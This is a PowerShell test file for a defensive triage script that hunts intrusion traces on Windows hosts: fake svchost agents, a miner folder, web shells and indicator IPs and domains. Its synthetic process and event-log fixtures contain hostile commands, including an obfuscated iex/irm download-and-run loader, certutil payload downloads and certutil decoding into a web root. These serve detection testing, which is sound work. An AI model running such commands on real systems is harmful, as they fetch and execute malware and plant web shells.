# Tests for host/tdgates-operator-server-c2-rotations-and-shared-nemesiis-sources.ps1.
# Usage: powershell.exe -NoProfile -ExecutionPolicy Bypass -File tests\host\tdgates-operator-server-c2-rotations-and-shared-nemesiis-sources.Tests.ps1
#
# The triage script runs in this process. Live-state cmdlets (Get-CimInstance, Get-ScheduledTask, Get-Item for Run keys,
# Get-NetTCPConnection, Get-DnsClientCache, Get-WinEvent, and Get-ChildItem for read errors) are replaced with functions
# that return synthetic records, so the test starts no process and creates no registry key, task or service.
# File checks use a fixture folder in the user's temp folder (removed at the end, default permissions).
# Exit: 0 when every check passes, 1 otherwise.
param([string]$Script = (Join-Path $PSScriptRoot '..\..\host\tdgates-operator-server-c2-rotations-and-shared-nemesiis-sources.ps1'))
Set-StrictMode -Version 2.0
$ErrorActionPreference = 'Stop'
$Script = (Resolve-Path -LiteralPath $Script).Path

$script:Checks = 0
$script:Failed = 0
function Expect([string]$Name, [bool]$Condition, [string]$Detail) {
    $script:Checks++
    if ($Condition) { Write-Output ("{0}=PASS" -f $Name) }
    else { $script:Failed++; Write-Output ("{0}=FAIL {1}" -f $Name, $Detail) }
}

# ----- synthetic state returned by the replacement cmdlets -----
$global:MockProcesses = @()
$global:MockProcessError = $false
$global:MockServices = @()
$global:MockTasks = @()
$global:MockTaskError = $false
$global:MockRunKeys = @{}
$global:MockConnections = @()
$global:MockNetworkError = $false
$global:MockDns = @()
$global:MockEvents = @{}
$global:MockDeniedRoots = @()

function New-Proc([int]$Id, [int]$ParentId, [string]$Name, $Path, $Cmd) {
    [pscustomobject]@{ ProcessId = $Id; ParentProcessId = $ParentId; Name = $Name; ExecutablePath = $Path; CommandLine = $Cmd }
}

function Get-CimInstance {
    [CmdletBinding()]
    param([string]$ClassName)
    switch ($ClassName) {
        'Win32_Process' { if ($global:MockProcessError) { throw 'Win32_Process query failed' }; $global:MockProcesses }
        'Win32_Service' { $global:MockServices }
        default { throw "unexpected class $ClassName" }
    }
}
function Get-ScheduledTask {
    [CmdletBinding()]
    param()
    if ($global:MockTaskError) { throw 'Get-ScheduledTask is unavailable' }
    $global:MockTasks
}
function Get-Item {
    [CmdletBinding()]
    param([string]$LiteralPath)
    if (-not $global:MockRunKeys.ContainsKey($LiteralPath)) {
        throw (New-Object System.Management.Automation.ItemNotFoundException ("Cannot find path '{0}' because it does not exist." -f $LiteralPath))
    }
    $values = $global:MockRunKeys[$LiteralPath]
    if ($values -is [string]) { throw (New-Object System.UnauthorizedAccessException $values) }
    $o = New-Object psobject
    Add-Member -InputObject $o -MemberType NoteProperty -Name Values -Value $values
    Add-Member -InputObject $o -MemberType ScriptMethod -Name GetValueNames -Value { @($this.Values.Keys) }
    Add-Member -InputObject $o -MemberType ScriptMethod -Name GetValue -Value { param($n) $this.Values[$n] }
    $o
}
function Get-NetTCPConnection {
    [CmdletBinding()]
    param()
    if ($global:MockNetworkError) { throw 'NetTCPIP module unavailable' }
    $global:MockConnections
}
function Get-DnsClientCache {
    [CmdletBinding()]
    param()
    if ($global:MockNetworkError) { throw 'DnsClient module unavailable' }
    $global:MockDns
}
function Get-WinEvent {
    [CmdletBinding()]
    param([hashtable]$FilterHashtable, [int]$MaxEvents)
    $key = '{0}:{1}' -f $FilterHashtable.LogName, $FilterHashtable.Id
    if (-not $global:MockEvents.ContainsKey($key)) {
        $ex = New-Object System.Exception 'No events were found that match the specified selection criteria.'
        $er = New-Object System.Management.Automation.ErrorRecord($ex, 'NoMatchingEventsFound,Microsoft.PowerShell.Commands.GetWinEventCommand', [System.Management.Automation.ErrorCategory]::ObjectNotFound, $null)
        $PSCmdlet.ThrowTerminatingError($er)
    }
    $value = $global:MockEvents[$key]
    if ($value -is [string]) { throw $value }
    $value
}
function Get-ChildItem {
    [CmdletBinding()]
    param([string]$LiteralPath, [switch]$Recurse, [int]$Depth = -1, [switch]$Force, [switch]$File, [switch]$Directory)
    if ($global:MockDeniedRoots -contains $LiteralPath) {
        Write-Error ("Access to the path '{0}' is denied." -f $LiteralPath)
        return
    }
    $inner = @{ LiteralPath = $LiteralPath; ErrorAction = 'SilentlyContinue' }
    if ($Recurse) { $inner.Recurse = $true }
    if ($Depth -ge 0) { $inner.Depth = $Depth }
    if ($Force) { $inner.Force = $true }
    if ($File) { $inner.File = $true }
    if ($Directory) { $inner.Directory = $true }
    Microsoft.PowerShell.Management\Get-ChildItem @inner
}

function Reset-Mocks {
    $global:MockProcesses = @(); $global:MockProcessError = $false; $global:MockServices = @(); $global:MockTasks = @()
    $global:MockTaskError = $false; $global:MockRunKeys = @{}; $global:MockConnections = @(); $global:MockNetworkError = $false
    $global:MockDns = @(); $global:MockEvents = @{}; $global:MockDeniedRoots = @()
}

# Run the triage script in this process and capture stdout, stderr and the exit code.
function Invoke-Triage([hashtable]$Parameters) {
    $writer = New-Object System.IO.StringWriter
    $previous = [Console]::Error
    [Console]::SetError($writer)
    try {
        $out = (& $Script @Parameters | Out-String)
        $code = $LASTEXITCODE
    } finally {
        [Console]::SetError($previous)
    }
    [pscustomobject]@{ Code = $code; Out = $out; Err = $writer.ToString() }
}

# ----- fixture folder for the file-based checks (inside the repo test tree) -----
$work = Join-Path ([System.IO.Path]::GetTempPath()) ('tdgates-pester-' + [guid]::NewGuid().ToString('N').Substring(0, 8))
try {
    $profiles = Join-Path $work 'Users'
    $victimTemp = Join-Path $profiles 'victim\AppData\Local\Temp'
    $winTemp = Join-Path $work 'WinTemp'
    $progData = Join-Path $work 'ProgramData'
    $web = Join-Path $work 'inetpub\wwwroot'
    $emptyDir = Join-Path $work 'Empty'
    New-Item -ItemType Directory -Path $victimTemp, $winTemp, $progData, (Join-Path $web 'app'), $emptyDir | Out-Null
    $base = @{ UserProfileRoots = @($profiles); WindowsTemp = $winTemp; ProgramDataRoot = $progData; WebRoots = @($web); RunKeys = @('HKCU:\Software\Fixture\Run'); SkipNetwork = $true }

    # ===== clean run with benign look-alikes =====
    Set-Content -Path (Join-Path $victimTemp 'svchost.log') -Value 'x'
    Set-Content -Path (Join-Path $winTemp 'o_toolong1.txt') -Value 'x'
    Set-Content -Path (Join-Path $winTemp 'report_a1b2c3.txt') -Value 'x'
    New-Item -ItemType Directory -Path (Join-Path $progData 'wmca-helper') | Out-Null
    Set-Content -Path (Join-Path $web 'app\index.php') -Value '<?php echo 1; ?>'
    Set-Content -Path (Join-Path $web 'app\old.aspx') -Value 'x'
    [System.IO.File]::SetLastWriteTime((Join-Path $web 'app\old.aspx'), (Get-Date).AddDays(-400))
    Reset-Mocks
    $global:MockProcesses = @(
        (New-Proc 4 0 'System' $null ''),
        (New-Proc 100 4 'svchost.exe' 'C:\Windows\System32\svchost.exe' 'C:\Windows\system32\svchost.exe -k netsvcs -p -s Schedule'),
        (New-Proc 101 4 'svchost.exe' 'C:\Windows\SysWOW64\svchost.exe' 'C:\Windows\SysWOW64\svchost.exe -k x'),
        (New-Proc 102 4 'svchost.exe' $null ''),
        (New-Proc 200 100 'w3wp.exe' 'C:\Windows\System32\inetsrv\w3wp.exe' 'c:\windows\system32\inetsrv\w3wp.exe -ap "DefaultAppPool"'),
        (New-Proc 201 200 'csc.exe' 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe' 'csc.exe /noconfig @C:\Windows\Temp\abcd1234.cmdline'),
        (New-Proc 300 1 'explorer.exe' 'C:\Windows\explorer.exe' 'C:\Windows\Explorer.EXE'),
        (New-Proc 301 300 'cmd.exe' 'C:\Windows\System32\cmd.exe' 'cmd.exe /c dir'),
        (New-Proc 302 300 'chrome.exe' 'C:\Program Files\Google\Chrome\Application\chrome.exe' 'chrome.exe --bypass-tunnel-for-testing --bypass-cache'),
        (New-Proc 303 300 'tdx.exe' 'C:\Program Files\Vendor\tdx\tdx.exe' 'tdx.exe --verbose'),
        (New-Proc 304 300 'tool.exe' 'C:\Program Files\Vendor\tool.exe' 'tool.exe --bypass-proxy-list')
    )
    $global:MockServices = @([pscustomobject]@{ Name = 'Schedule'; PathName = 'C:\Windows\system32\svchost.exe -k netsvcs -p' })
    $global:MockTasks = @([pscustomobject]@{ TaskName = 'Cleanup'; TaskPath = '\Microsoft\Windows\DiskCleanup\'; Actions = @([pscustomobject]@{ Execute = 'C:\Windows\System32\cleanmgr.exe'; Arguments = '/autoclean' }) })
    $global:MockRunKeys = @{ 'HKCU:\Software\Fixture\Run' = @{ Benign = '"C:\Program Files\Vendor\tool.exe" --silent' } }
    $r = Invoke-Triage $base
    Expect 'clean_behavior' (($r.Code -eq 0) -and ($r.Out.Trim() -eq '') -and ($r.Err.Trim() -eq '')) ("exit={0}`nout={1}`nerr={2}" -f $r.Code, $r.Out, $r.Err)

    # ===== process check: positives =====
    Reset-Mocks
    $global:MockProcesses = @(
        (New-Proc 1001 300 'svchost.exe' 'C:\Users\svc_web\AppData\Local\Temp\svchost.exe' 'C:\Users\svc_web\AppData\Local\Temp\svchost.exe --bypass'),
        (New-Proc 1002 300 'tdx.exe' 'C:\Users\Administrator\AppData\Local\Temp\tdx.exe' '"C:\Users\Administrator\AppData\Local\Temp\tdx.exe" --bypass'),
        (New-Proc 1003 300 'svchost.exe' 'C:\Windows\Temp\svchost.exe' 'C:\Windows\Temp\svchost.exe --nosb'),
        (New-Proc 1004 300 'svchost.exe' 'C:\Users\Public\svchost.exe' 'C:\Users\Public\svchost.exe'),
        (New-Proc 1005 300 'agent.exe' 'C:\Users\x\Downloads\agent.exe' 'C:\Users\x\Downloads\agent.exe --bypass'),
        (New-Proc 1006 300 'nm-helper.exe' 'C:\ProgramData\wmca-1a2b3c4d\nm-helper.exe' 'C:\ProgramData\wmca-1a2b3c4d\nm-helper.exe -c C:\ProgramData\wmca-1a2b3c4d\nm.conf'),
        (New-Proc 1007 200 'powershell.exe' 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' 'powershell.exe iex(irm(''http:{0}{0}149.104.111.71{0}x''-f[char]47))'),
        (New-Proc 1008 200 'certutil.exe' 'C:\Windows\System32\certutil.exe' 'certutil -decode C:\Windows\Temp\a.b64 C:\inetpub\wwwroot\a.aspx'),
        (New-Proc 1009 200 'cmd.exe' 'C:\Windows\System32\cmd.exe' 'cmd.exe /c whoami'),
        (New-Proc 200 100 'w3wp.exe' 'C:\Windows\System32\inetsrv\w3wp.exe' 'w3wp.exe -ap DefaultAppPool')
    )
    $r = Invoke-Triage $base
    Expect 'process_positive_exit_code' ($r.Code -eq 1) ("exit={0}`n{1}" -f $r.Code, $r.Out)
    Expect 'temp_svchost_bypass' ($r.Out -match 'TEMP-AGENT-PROCESS pid=1001 ') $r.Out
    Expect 'temp_svchost_bypass_arg' ($r.Out -match 'BYPASS-ARG pid=1001 ') $r.Out
    Expect 'temp_tdx_bypass' ($r.Out -match 'TEMP-AGENT-PROCESS pid=1002 ') $r.Out
    Expect 'windows_temp_svchost_nosb' (($r.Out -match 'TEMP-AGENT-PROCESS pid=1003 ') -and ($r.Out -match 'BYPASS-ARG pid=1003 ')) $r.Out
    Expect 'svchost_off_system32' ($r.Out -match 'SVCHOST-OFF-PATH pid=1004 ') $r.Out
    Expect 'bypass_arg_any_image' (($r.Out -match 'BYPASS-ARG pid=1005 ') -and ($r.Out -notmatch 'TEMP-AGENT-PROCESS pid=1005 ')) $r.Out
    Expect 'wmca_miner_process' ($r.Out -match 'WMCA-MINER-PROCESS pid=1006 ') $r.Out
    Expect 'w3wp_powershell_child' ($r.Out -match 'W3WP-CHILD pid=1007 ') $r.Out
    Expect 'w3wp_certutil_child' ($r.Out -match 'W3WP-CHILD pid=1008 ') $r.Out
    Expect 'w3wp_cmd_child' ($r.Out -match 'W3WP-CHILD pid=1009 ') $r.Out

    # ===== process check: negatives (covered by the clean run above) and inventory failure =====
    Reset-Mocks
    $global:MockProcessError = $true
    $r = Invoke-Triage $base
    Expect 'process_inventory_failure_exit_2' ($r.Code -eq 2) ("exit={0}`n{1}`n{2}" -f $r.Code, $r.Out, $r.Err)
    Expect 'process_inventory_failure_message' ($r.Err -match 'COVERAGE ERROR: process inventory unavailable') $r.Err

    # ===== services, scheduled tasks and Run keys =====
    Reset-Mocks
    $global:MockServices = @(
        [pscustomobject]@{ Name = 'Updater'; PathName = '"C:\Users\svc_web\AppData\Local\Temp\svchost.exe" --bypass' },
        [pscustomobject]@{ Name = 'Miner'; PathName = 'C:\ProgramData\wmca-1a2b3c4d\nm-helper.exe -c C:\ProgramData\wmca-1a2b3c4d\nm.conf' },
        [pscustomobject]@{ Name = 'Schedule'; PathName = 'C:\Windows\system32\svchost.exe -k netsvcs -p' }
    )
    $global:MockTasks = @(
        [pscustomobject]@{ TaskName = 'Sync'; TaskPath = '\'; Actions = @([pscustomobject]@{ Execute = 'C:\Users\victim\AppData\Local\Temp\tdx.exe'; Arguments = '--bypass' }) },
        [pscustomobject]@{ TaskName = 'ComHandler'; TaskPath = '\Microsoft\Windows\X\'; Actions = @([pscustomobject]@{ ClassId = '{00000000-0000-0000-0000-000000000000}'; Data = '' }) },
        [pscustomobject]@{ TaskName = 'Cleanup'; TaskPath = '\Microsoft\Windows\DiskCleanup\'; Actions = @([pscustomobject]@{ Execute = 'C:\Windows\System32\cleanmgr.exe'; Arguments = '/autoclean' }) }
    )
    $global:MockRunKeys = @{
        'HKCU:\Software\Fixture\Run' = @{ Updater = '"C:\Users\victim\AppData\Local\Temp\svchost.exe" --bypass'; Benign = '"C:\Program Files\Vendor\tool.exe" --silent' }
        'HKLM:\Software\Fixture\RunDenied' = 'Requested registry access is not allowed.'
    }
    $p = $base.Clone(); $p.RunKeys = @('HKCU:\Software\Fixture\Run', 'HKCU:\Software\Fixture\Missing', 'HKLM:\Software\Fixture\RunDenied')
    $r = Invoke-Triage $p
    Expect 'autostart_exit_code' ($r.Code -eq 1) ("exit={0}`n{1}`n{2}" -f $r.Code, $r.Out, $r.Err)
    Expect 'service_temp_agent' ($r.Out -match 'SERVICE name=Updater ') $r.Out
    Expect 'service_miner' ($r.Out -match 'SERVICE name=Miner ') $r.Out
    Expect 'service_real_svchost_silent' ($r.Out -notmatch 'name=Schedule') $r.Out
    Expect 'scheduled_task_temp_agent' ($r.Out -match 'SCHEDULED-TASK name=\\Sync ') $r.Out
    Expect 'scheduled_task_com_action_no_crash' (($r.Out -notmatch 'ComHandler') -and ($r.Err -notmatch 'scheduled task inventory unavailable')) ($r.Out + $r.Err)
    Expect 'scheduled_task_cleanup_silent' ($r.Out -notmatch 'Cleanup') $r.Out
    Expect 'run_key_temp_agent' ($r.Out -match 'RUN-KEY key=HKCU:\\Software\\Fixture\\Run name=Updater ') $r.Out
    Expect 'run_key_benign_silent' ($r.Out -notmatch 'name=Benign') $r.Out
    Expect 'run_key_missing_silent' ($r.Err -notmatch 'Missing') $r.Err
    Expect 'run_key_denied_is_coverage_error' ($r.Err -match 'COVERAGE ERROR: Run key unreadable HKLM:\\Software\\Fixture\\RunDenied') $r.Err
    Reset-Mocks
    $global:MockTaskError = $true
    $r = Invoke-Triage $base
    Expect 'task_inventory_failure_exit_2' (($r.Code -eq 2) -and ($r.Err -match 'COVERAGE ERROR: scheduled task inventory unavailable')) ("exit={0}`n{1}`n{2}" -f $r.Code, $r.Out, $r.Err)

    # ===== network and DNS cache =====
    Reset-Mocks
    $global:MockProcesses = @((New-Proc 4242 300 'agent.exe' 'C:\Users\x\agent.exe' 'agent.exe'))
    $global:MockConnections = @(
        [pscustomobject]@{ RemoteAddress = '130.94.37.220'; RemotePort = 8443; State = 'Established'; OwningProcess = 4242 },
        [pscustomobject]@{ RemoteAddress = '149.104.111.71'; RemotePort = 80; State = 'SynSent'; OwningProcess = 999999 },
        [pscustomobject]@{ RemoteAddress = '203.0.113.5'; RemotePort = 443; State = 'Established'; OwningProcess = 4242 },
        [pscustomobject]@{ RemoteAddress = '130.94.37.2200'; RemotePort = 443; State = 'Established'; OwningProcess = 4242 }
    )
    $global:MockDns = @(
        [pscustomobject]@{ Entry = 'cdn.876553.xyz'; Type = 1; Data = '104.21.71.15' },
        [pscustomobject]@{ Entry = '123872.xyz'; Type = 1; Data = '104.21.0.1' },
        [pscustomobject]@{ Entry = 'cloudfare.agency'; Type = 1; Data = '104.21.0.2' },
        [pscustomobject]@{ Entry = 'pub-9f713b44098e49fc88246a955a24dd58.r2.dev'; Type = 1; Data = '172.66.0.1' },
        [pscustomobject]@{ Entry = 'pub-9156483da38d45109355f96a7ae12cc1.r2.dev'; Type = 1; Data = '172.66.0.4' },
        [pscustomobject]@{ Entry = 'td-pool-01.f1push-eino.workers.dev'; Type = 1; Data = '172.66.0.2' },
        [pscustomobject]@{ Entry = 'gcc-delivering-yet-silver.trycloudflare.com'; Type = 1; Data = '172.67.0.1' },
        [pscustomobject]@{ Entry = 'pub-0123456789abcdef0123456789abcdef.r2.dev'; Type = 1; Data = '172.66.0.3' },
        [pscustomobject]@{ Entry = 'www.cloudflare.com'; Type = 1; Data = '104.16.0.1' },
        [pscustomobject]@{ Entry = 'notcloudfare.agency'; Type = 1; Data = '203.0.113.9' },
        [pscustomobject]@{ Entry = '123872.xyz.example.com'; Type = 1; Data = '203.0.113.10' }
    )
    $p = $base.Clone(); $p.Remove('SkipNetwork')
    $r = Invoke-Triage $p
    Expect 'network_exit_code' ($r.Code -eq 1) ("exit={0}`n{1}`n{2}" -f $r.Code, $r.Out, $r.Err)
    Expect 'ioc_connection_with_owner' ($r.Out -match 'IOC-CONNECTION remote=130\.94\.37\.220:8443 state=Established pid=4242 name=agent\.exe') $r.Out
    Expect 'ioc_connection_unknown_owner' ($r.Out -match 'IOC-CONNECTION remote=149\.104\.111\.71:80 ') $r.Out
    Expect 'unlisted_connection_silent' (($r.Out -notmatch '203\.0\.113\.5') -and ($r.Out -notmatch '130\.94\.37\.2200')) $r.Out
    foreach ($name in 'cdn.876553.xyz', '123872.xyz ', 'cloudfare.agency', 'pub-9f713b44098e49fc88246a955a24dd58.r2.dev', 'pub-9156483da38d45109355f96a7ae12cc1.r2.dev', 'td-pool-01.f1push-eino.workers.dev', 'gcc-delivering-yet-silver.trycloudflare.com') {
        Expect ('dns_cache_' + $name.Trim()) ($r.Out -match ('IOC-DNS-CACHE name=' + [regex]::Escape($name))) $r.Out
    }
    Expect 'dns_cache_lookalikes_silent' ($r.Out -notmatch 'pub-0123456789abcdef|www\.cloudflare\.com|notcloudfare|123872\.xyz\.example') $r.Out
    $p2 = $base.Clone()
    $r = Invoke-Triage $p2
    Expect 'skip_network_ignores_ioc_state' ($r.Code -eq 0) ("exit={0}`n{1}" -f $r.Code, $r.Out)
    Reset-Mocks
    $global:MockNetworkError = $true
    $p = $base.Clone(); $p.Remove('SkipNetwork')
    $r = Invoke-Triage $p
    Expect 'network_failure_exit_2' (($r.Code -eq 2) -and ($r.Err -match 'COVERAGE ERROR: TCP connection inventory unavailable') -and ($r.Err -match 'COVERAGE ERROR: DNS client cache unavailable')) ("exit={0}`n{1}`n{2}" -f $r.Code, $r.Out, $r.Err)

    # ===== event logs =====
    Reset-Mocks
    $now = Get-Date
    $global:MockEvents = @{
        'Microsoft-Windows-PowerShell/Operational:4104' = @(
            [pscustomobject]@{ Message = 'Creating Scriptblock text (1 of 1): irm https://acct.r2.cloudflarestorage.com/nm-mirrors/agent-windows.exe -OutFile $env:TEMP\svchost.exe'; TimeCreated = $now },
            [pscustomobject]@{ Message = 'Creating Scriptblock text (1 of 1): iex(irm(''http:{0}{0}149.104.111.71{0}x''-f[char]47))'; TimeCreated = $now },
            [pscustomobject]@{ Message = 'Creating Scriptblock text (1 of 1): Get-Process | Sort-Object CPU'; TimeCreated = $now }
        )
        'Security:4688' = @(
            [pscustomobject]@{ Message = 'A new process has been created. Process Command Line: certutil -urlcache -split -f http://203.0.113.5/a C:\Users\u\AppData\Local\Temp\svchost.exe'; TimeCreated = $now },
            [pscustomobject]@{ Message = 'A new process has been created. Process Command Line: certutil -hashfile C:\a.msi SHA256'; TimeCreated = $now }
        )
    }
    $p = $base.Clone(); $p.ScanEventLogs = $true; $p.MaxEvents = 50
    $r = Invoke-Triage $p
    Expect 'eventlog_exit_code' ($r.Code -eq 1) ("exit={0}`n{1}`n{2}" -f $r.Code, $r.Out, $r.Err)
    Expect 'eventlog_r2_download' ($r.Out -match 'EVENT-LOG log=Microsoft-Windows-PowerShell/Operational id=4104 .*r2\.cloudflarestorage\.com') $r.Out
    Expect 'eventlog_char47_loader' ($r.Out -match 'EVENT-LOG log=Microsoft-Windows-PowerShell/Operational id=4104 .*-f\[char\]47') $r.Out
    Expect 'eventlog_certutil_svchost' ($r.Out -match 'EVENT-LOG log=Security id=4688 .*certutil -urlcache') $r.Out
    Expect 'eventlog_benign_silent' ($r.Out -notmatch 'Get-Process|-hashfile') $r.Out
    Reset-Mocks
    $global:MockEvents = @{ 'Microsoft-Windows-PowerShell/Operational:4104' = 'The channel is disabled.' }
    $r = Invoke-Triage $p
    Expect 'eventlog_error_exit_2' (($r.Code -eq 2) -and ($r.Err -match 'COVERAGE ERROR: event log Microsoft-Windows-PowerShell/Operational id 4104 unavailable')) ("exit={0}`n{1}`n{2}" -f $r.Code, $r.Out, $r.Err)
    Reset-Mocks
    $r = Invoke-Triage $p
    Expect 'eventlog_no_matching_events_is_clean' ($r.Code -eq 0) ("exit={0}`n{1}`n{2}" -f $r.Code, $r.Out, $r.Err)

    # ===== file checks against the fixture folder =====
    Reset-Mocks
    Set-Content -Path (Join-Path $victimTemp 'svchost.exe') -Value 'fixture'
    Set-Content -Path (Join-Path $victimTemp 'tdx.exe') -Value 'fixture'
    Set-Content -Path (Join-Path $victimTemp 'svchost.exe_0.b64') -Value 'fixture'
    Set-Content -Path (Join-Path $winTemp 'svchost.exe') -Value 'fixture'
    Set-Content -Path (Join-Path $winTemp 'o_a1B2c3.txt') -Value 'fixture'
    New-Item -ItemType Directory -Path (Join-Path $progData 'wmca-1a2b3c4d') | Out-Null
    foreach ($n in 'nm-helper.exe', 'nm.conf', 'nm-dog.bat') { Set-Content -Path (Join-Path $progData ('wmca-1a2b3c4d\' + $n)) -Value 'fixture' }
    Set-Content -Path (Join-Path $web 'app\x.php') -Value "<?php define('AG_SELF',__FILE__);"
    Set-Content -Path (Join-Path $web 'app\agent.php') -Value '<?php echo 1;'
    [System.IO.File]::WriteAllBytes((Join-Path $web 'app\yoo.jpg'), ([byte[]](0xFF, 0xD8, 0xFF, 0xE0) + [System.Text.Encoding]::ASCII.GetBytes('<?php echo 1; ?>')))
    Set-Content -Path (Join-Path $web 'app\Default.aspx') -Value 'x'
    Set-Content -Path (Join-Path $web 'app\svchost.exe_1.b64') -Value 'fixture'
    $old = Join-Path $web 'app\old.aspx'
    [System.IO.File]::SetLastWriteTime($old, (Get-Date).AddDays(-400))
    $r = Invoke-Triage $base
    $out = $r.Out
    Expect 'file_exit_code' ($r.Code -eq 1) ("exit={0}`n{1}`n{2}" -f $r.Code, $out, $r.Err)
    foreach ($check in @(
            @('temp_agent_file_svchost', 'TEMP-AGENT-FILE path=.*victim\\AppData\\Local\\Temp\\svchost\.exe '),
            @('temp_agent_file_tdx', 'TEMP-AGENT-FILE path=.*victim\\AppData\\Local\\Temp\\tdx\.exe '),
            @('chunked_base64_in_temp', 'TEMP-AGENT-FILE path=.*victim\\AppData\\Local\\Temp\\svchost\.exe_0\.b64 '),
            @('windows_temp_agent', 'TEMP-AGENT-FILE path=.*WinTemp\\svchost\.exe '),
            @('nemesiis_output', 'NEMESIIS-OUTPUT-FILE path=.*WinTemp\\o_a1B2c3\.txt '),
            @('wmca_folder', 'WMCA-FOLDER path=.*wmca-1a2b3c4d '),
            @('wmca_helper', 'WMCA-MINER-FILE path=.*wmca-1a2b3c4d\\nm-helper\.exe '),
            @('wmca_conf', 'WMCA-MINER-FILE path=.*wmca-1a2b3c4d\\nm\.conf '),
            @('wmca_watchdog', 'WMCA-MINER-FILE path=.*wmca-1a2b3c4d\\nm-dog\.bat '),
            @('php_edition_stub', 'PHP-EDITION-STUB path=.*app\\x\.php '),
            @('jpeg_php_polyglot', 'JPEG-PHP-POLYGLOT path=.*app\\yoo\.jpg '),
            @('chunked_base64_in_web_root', 'CHUNKED-BASE64-FILE path=.*app\\svchost\.exe_1\.b64 '),
            @('review_php_name', 'REVIEW-WEB-FILE-NAME path=.*app\\agent\.php '),
            @('review_recent_aspx', 'REVIEW-RECENT-ASPX path=.*app\\Default\.aspx ')
        )) {
        Expect $check[0] ($out -match $check[1]) ("pattern {0} not in output`n{1}" -f $check[1], $out)
    }
    Expect 'review_lines_present' (@($out -split "`n" | Where-Object { $_ -match '^REVIEW-' }).Count -ge 2) $out
    Expect 'old_aspx_silent' ($out -notmatch 'old\.aspx') $out
    Expect 'lookalike_names_silent' ($out -notmatch 'svchost\.log|o_toolong1|report_a1b2c3|wmca-helper|index\.php') $out
    # Review lines alone must not change the exit code.
    $reviewWeb = Join-Path $work 'inetpub2'
    New-Item -ItemType Directory -Path $reviewWeb | Out-Null
    Set-Content -Path (Join-Path $reviewWeb 'Default.aspx') -Value 'x'
    Set-Content -Path (Join-Path $reviewWeb 'agent.php') -Value '<?php echo 1;'
    $p = @{ UserProfileRoots = @($emptyDir); WindowsTemp = $emptyDir; ProgramDataRoot = $emptyDir; WebRoots = @($reviewWeb); RunKeys = @('HKCU:\Software\Fixture\Run'); SkipNetwork = $true }
    $r = Invoke-Triage $p
    Expect 'review_only_exit_0' (($r.Code -eq 0) -and ($r.Out -match 'REVIEW-RECENT-ASPX') -and ($r.Out -match 'REVIEW-WEB-FILE-NAME')) ("exit={0}`n{1}" -f $r.Code, $r.Out)

    # ===== read errors (mocked Get-ChildItem failure) =====
    Reset-Mocks
    $denied = Join-Path $work 'Denied'
    New-Item -ItemType Directory -Path $denied | Out-Null
    $global:MockDeniedRoots = @($denied)
    $p = @{ UserProfileRoots = @((Join-Path $work 'NoProfiles')); WindowsTemp = $denied; ProgramDataRoot = $emptyDir; WebRoots = @($reviewWeb); RunKeys = @('HKCU:\Software\Fixture\Run'); SkipNetwork = $true }
    $r = Invoke-Triage $p
    Expect 'read_error_without_match_exit_2' (($r.Code -eq 2) -and ($r.Err -match 'COVERAGE ERROR: scan failed under .*Denied')) ("exit={0}`n{1}`n{2}" -f $r.Code, $r.Out, $r.Err)
    foreach ($name in 'UserProfileRoots', 'ProgramDataRoot') {
        $q = @{ UserProfileRoots = @($emptyDir); WindowsTemp = $emptyDir; ProgramDataRoot = $emptyDir; WebRoots = @($emptyDir); RunKeys = @('HKCU:\Software\Fixture\Run'); SkipNetwork = $true }
        Expect "list_error_baseline_$name" ((Invoke-Triage $q).Code -eq 0) 'the empty fixture is not clean'
        $q[$name] = $denied
        $r = Invoke-Triage $q
        Expect "list_error_$name" (($r.Code -eq 2) -and ($r.Err -match 'COVERAGE ERROR: (profile|folder) list failed under .*Denied')) ("exit={0}`n{1}`n{2}" -f $r.Code, $r.Out, $r.Err)
    }
    # A relative path belongs to the current folder; a path on a missing drive is not there, which is no error.
    New-Item -ItemType Directory -Path (Join-Path $work 'site') | Out-Null
    Set-Content -Path (Join-Path $work 'site\agent.php') -Value "<?php define('AG_SELF', 1);"
    $free = [char[]](68..90) | Where-Object { [System.IO.DriveInfo]::new("$_").DriveType -eq 'NoRootDirectory' } | Select-Object -Last 1
    $q = @{ UserProfileRoots = @($emptyDir); WindowsTemp = $emptyDir; ProgramDataRoot = $emptyDir; WebRoots = @('.\site'); RunKeys = @('HKCU:\Software\Fixture\Run'); SkipNetwork = $true }
    Push-Location $work
    try { $r = Invoke-Triage $q; $q.WebRoots = @("${free}:\site"); $gone = Invoke-Triage $q } finally { Pop-Location }
    Expect 'relative_web_root_is_scanned' (($r.Code -eq 1) -and ($r.Out -match 'PHP-EDITION-STUB')) ("exit={0}`n{1}`n{2}" -f $r.Code, $r.Out, $r.Err)
    Expect 'web_root_on_missing_drive_is_quiet' (($gone.Code -eq 0) -and ($gone.Err.Trim() -eq '')) ("exit={0}`n{1}`n{2}" -f $gone.Code, $gone.Out, $gone.Err)
    # Windows can also refuse the check whether a path exists; the run goes on and reports it.
    function Test-Path { [CmdletBinding()] param([string]$LiteralPath) if ($LiteralPath -like '*\applicationHost.config') { throw (New-Object System.UnauthorizedAccessException 'Access is denied (synthetic)') }; Microsoft.PowerShell.Management\Test-Path -LiteralPath $LiteralPath }
    $q = @{ UserProfileRoots = @($emptyDir); WindowsTemp = $emptyDir; ProgramDataRoot = $emptyDir; RunKeys = @('HKCU:\Software\Fixture\Run'); SkipNetwork = $true }
    try { $r = Invoke-Triage $q } catch { $r = [pscustomobject]@{ Code = -1; Out = ''; Err = "stopped early: $_" } } finally { Remove-Item Function:\Test-Path }
    Expect 'iis_config_denied_is_coverage_error' (($r.Code -eq 2) -and ($r.Err -match 'IIS site configuration unreadable')) ("exit={0}`n{1}`n{2}" -f $r.Code, $r.Out, $r.Err)
    $matchRoot = Join-Path $work 'ProgramDataWithMiner'
    New-Item -ItemType Directory -Path (Join-Path $matchRoot 'wmca-0a0b0c0d') | Out-Null
    Set-Content -Path (Join-Path $matchRoot 'wmca-0a0b0c0d\nm-helper.exe') -Value 'fixture'
    $p.ProgramDataRoot = $matchRoot
    $r = Invoke-Triage $p
    Expect 'read_error_with_match_exit_1' ($r.Code -eq 1) ("exit={0}`n{1}`n{2}" -f $r.Code, $r.Out, $r.Err)
    Expect 'read_error_with_match_printed' ($r.Out -match 'WMCA-MINER-FILE path=.*wmca-0a0b0c0d\\nm-helper\.exe ') $r.Out
    Expect 'read_error_with_match_error_reported' ($r.Err -match 'COVERAGE ERROR: scan failed under .*Denied') $r.Err
} finally {
    if (Test-Path -LiteralPath $work) { Remove-Item -LiteralPath $work -Recurse -Force -ErrorAction SilentlyContinue }
}

